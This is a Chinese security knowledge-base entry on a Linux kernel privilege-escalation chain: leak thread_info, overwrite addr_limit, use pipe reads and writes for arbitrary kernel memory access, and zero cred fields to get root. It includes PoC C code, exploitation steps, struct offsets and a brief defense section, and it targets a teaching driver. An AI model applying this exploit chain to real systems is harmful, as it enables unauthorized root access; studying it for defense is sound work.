---
id: binary-pwn-kernel-thread-info-addr-limit-stack-mask-pipe-arb-rw-cred-lpe
title: 内核栈地址泄露 → thread_info = 栈地址 & ~(THREAD_SIZE-1)（0x4000 对齐）→ 改 thread_info->addr_limit（偏移 0x18）为 0xffffffffffffffff → pipe write/read 组成 kmemcpy 任意内核读写 → thread_info->task 找 task_struct，清零 real_cred 指向的 cred 字段提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-thread-info-addr-limit-stack-mask-pipe-arbitrary-rw-cred-lpe
tags:
- kernel
- pwn
- addr-limit
- thread-info
- arbitrary-read-write
- pipe
- cred
- privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1461
  verified_at: '2026-12-21T07:14:11+08:00'
  notes: 已对照原文核对；栈地址 & ~(THREAD_SIZE-1) 得 thread_info、addr_limit@0x18 写 0xff、pipe+kmemcpy 任意读写、real_cred@0x5a8 前 0x1c 清零点与原文 EXP 及运行截图一致。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-thread-info-addr-limit-stack-mask-pipe-arb-rw-cred-lpe/
draft: false
kb_aliases:
- thread_info addr_limit 提权
- addr_limit 改 0xffffffffffffffff
- 栈地址算 thread_info
- pipe 任意地址读写
- kmemcpy
- 修改 cred 提权
- THREAD_SIZE 0x4000 对齐
---

## 一句话结论

驱动把内核栈上局部变量的地址（如 `&retval`）泄露给用户态；thread_info 位于内核栈顶部且按 THREAD_SIZE（x86_64 4.x 为 0x4000）对齐，故 `thread_info = stack_addr & 0xFFFFFFFFFFFFC000`。把 `thread_info->addr_limit`（64 位偏移 0x18）改成 0xffffffffffffffff 后，`access_ok` 不再拦截内核地址，用 `write(pipefd[1], src, n); read(pipefd[0], dest, n);` 组成的 `kmemcpy` 即可任意读写内核内存；再沿 `thread_info->task` 到 task_struct，把 `real_cred`（偏移 0x5a8）指向的 cred 前 0x1c 字节清零（uid/gid/euid...），`system("sh")` 得 root。

## 原理

- **thread_info 的位置**：`union thread_union { struct thread_info thread_info; unsigned long stack[THREAD_SIZE/sizeof(long)]; }`，thread_info 在栈顶（低地址端），栈地址与 THREAD_SIZE 对齐。x86_64 4.4：`arch/x86/include/asm/page_64_types.h` 里 `THREAD_SIZE_ORDER = 2 + KASAN_STACK_ORDER`，`PAGE_SIZE=4096` → `THREAD_SIZE = 4096 << 2 = 0x4000`（THREAD_SIZE 也可能是 4k/8k/16k，视架构/配置）。所以任意栈上局部变量地址 `p_stack` 向下取整 `p_stack & 0xFFFFFFFFFFFFC000` 即得 `thread_info` 地址。
- **thread_info 布局（64 位）**：`task`(0x0)、`flags`(0x8)、`status`(0xc)、`cpu`(0x10)、`addr_limit`(0x18)，其后是 sig_on_uaccess_error/uaccess_err 位域。`addr_limit`（mm_segment_t，实际 unsigned long）是 access_ok 判断「用户地址上限」的依据；设为 `0xffffffffffffffff` 后任何内核地址都被当作合法用户地址。
- **pipe 中转的 kmemcpy**：`int kmemcpy(void *dest, void *src, size_t size){ write(pipefd[1], src, size); read(pipefd[0], dest, size); }`。write 侧把 src 经 copy_from_user 拷进内核 pipe buffer，read 侧把 pipe buffer 经 copy_to_user 拷到 dest；addr_limit=-1 使两处 access_ok 都放行内核地址。原文注：泄露内核数据时 dest/src 都是内核地址并要关 SMAP；写内核数据时 dest 内核、src 用户态。
- **定位 cred**：`thread_info->task` 即当前进程 task_struct 地址；`task_struct->real_cred` 偏移 0x5a8（gdb `p &((struct task_struct*)0)->real_cred`），其相邻 8 字节（+8）就是 `cred` 指针（两者通常指向同一 cred 对象，因为 fork 时复制同一份）。`struct cred` 开头依次是 usage、uid、gid、suid、sgid、euid、egid、fsuid、fsgid；把起始 0x1c 字节清零，uid/euid/egid 等即为 0，可 `system("sh")` 得 root。
- **原文 exp 的细节**：`kmemcpy(real_cred+8, &real_cred, 8)` 本意是改 task_struct->cred，但该地址落在 cred 结构体 +8（gid 字段），截图里 `gid=102024512` 的怪值即由此而来；task_struct->cred 正确位置是 task_addr+0x5a8+8。由于 real_cred 与 cred 本就指向同一对象，清零后 uid/egid=0 已够提权（`id` 显示 uid=0 egid=0 groups=1000）。
- **前提**：需要一个任意栈地址泄露（本例驱动 cmd 5 用 `put_user(info, &p_arg->addr)` 把算好的 thread_info 地址返回，并直接 `memset(&info->addr_limit, 0xff, 8)` 模拟写）；内核未开 SMAP（否则内核地址访问受阻）或已绕过；KPTI 不影响该数据攻击。

## 触发条件

- 存在内核栈地址泄露（驱动把栈上局部变量地址/`thread_info` 地址返给用户），或其它可推出 thread_info 地址的泄露。
- 可修改 `thread_info->addr_limit`（本例为教学驱动的模拟写；真实漏洞需任意写原语）。
- `pipe()` 可用；目标内核 5.10 之前（`set_fs`/addr_limit 机制仍在），x86_64 4.x THREAD_SIZE=0x4000。
- 无 SMAP 或已关（`-cpu kvm64,+smep` 而无 smap）；KASLR 不影响（全程走指针；偏移按目标内核定）。

## 利用步骤

1. 触发信息泄露拿到 `thread_info` 地址（`p.addr`），或由任意栈地址 `& ~(THREAD_SIZE-1)` 算出。
2. `pipe(pipefd)` 初始化 pipe。
3. `kmemcpy(buf, info, 16)` 读出 `thread_info->task` → `task_addr`。
4. `kmemcpy(buf, task_addr+0x5a8, 16)` 读出 `real_cred` 与相邻的 `cred` 指针。
5. 构造 0x1c 字节全零缓冲，`kmemcpy(real_cred, zeros, 0x1c)` 清零 uid..fsuid。
6. 若需显式同步 cred 指针：`kmemcpy(task_addr+0x5b0, &real_cred, 8)`（原文 exp 写成了 real_cred+8，见原理）。
7. `system("sh")`；`id` 确认 uid=0。

## PoC

```c
struct param { size_t len; char *buf; char *addr; };   // 教学驱动参数
int pipefd[2];
int kmemcpy(void *dest, void *src, size_t size) {
    write(pipefd[1], src, size);
    read(pipefd[0], dest, size);
    return size;
}

ioctl(fd, 5, &p);                  // 泄露（模拟）并改 addr_limit：p.addr = thread_info
char *info = p.addr;
pipe(pipefd);
kmemcpy(buf, info, 16);
void *task_addr = (void *)(*(long *)buf);       // thread_info->task
kmemcpy(buf, task_addr + 0x5a8, 16);
char *real_cred = (void *)(*(long *)buf);       // task_struct->real_cred
char *zeros = malloc(0x1c); memset(zeros, 0, 0x1c);
kmemcpy(real_cred, zeros, 0x1c);                // 清 uid/gid/euid...
kmemcpy(real_cred + 8, &real_cred, 8);          // 原文 exp 原样（实际写进 cred+8；见原理）
system("sh");
```

原文运行结果：`uid=0 gid=102024512 egid=0 groups=1000(...)`，已拿到 root（gid 怪值来自上面那句 real_cred+8 写入）。

## 变体与关联

- 同 addr_limit 改写的 CVE 路线：[[binary-pwn-kernel-cve-2014-3153-futex-requeue-rt-waiter-plist-addrlimit-cred-lpe]]、[[binary-pwn-kernel-cve-2019-2215-binder-thread-uaf-iovec-addrlimit-cred-lpe]]（经漏洞写 addr_limit 后同样用任意读写改 cred）。
- 任意读写后的 cred 打法：[[binary-pwn-kernel-prctl-comm-directmap-scan-cred-zero-lpe]]、[[binary-pwn-kernel-task-struct-comm-scan-init-cred-lpe]]。
- 数据攻击 cred 的其它入口：[[binary-pwn-kernel-babydriver-cred-struct-uaf-hijack]]、[[binary-pwn-kernel-heap-overflow-adjacent-cred-struct-kmalloc-192-fork-lpe]]。
- 原文还提到用 `set_fs` 宏（设 thread_info->addr_limit 的内核函数）的绕过思路，未展开。
- 变体：`addr_limit` 也可改成 0x7fffffffffff 之类有限值；新内核（5.10+）移除 addr_limit、`CONFIG_THREAD_INFO_IN_TASK` 后 thread_info 结构不再在栈上，该链失效。

## 检测与防御

- 内核侧：不要把栈地址/thread_info 地址泄露给用户态（kptr_restrict/%pK 限制指针打印），也不要在可触发的 ioctl 里 put_user 内核指针；升级到移除 addr_limit 的内核（5.10+）。
- 加固：SMAP、SMEP、KASLR、KPTI；限制 ioctl 的任意拷贝。
- 检测：请求参数/驱动日志中出现内核栈指针；`pipe` 与字符设备 ioctl 组合的异常访问；uid/euid 突变。
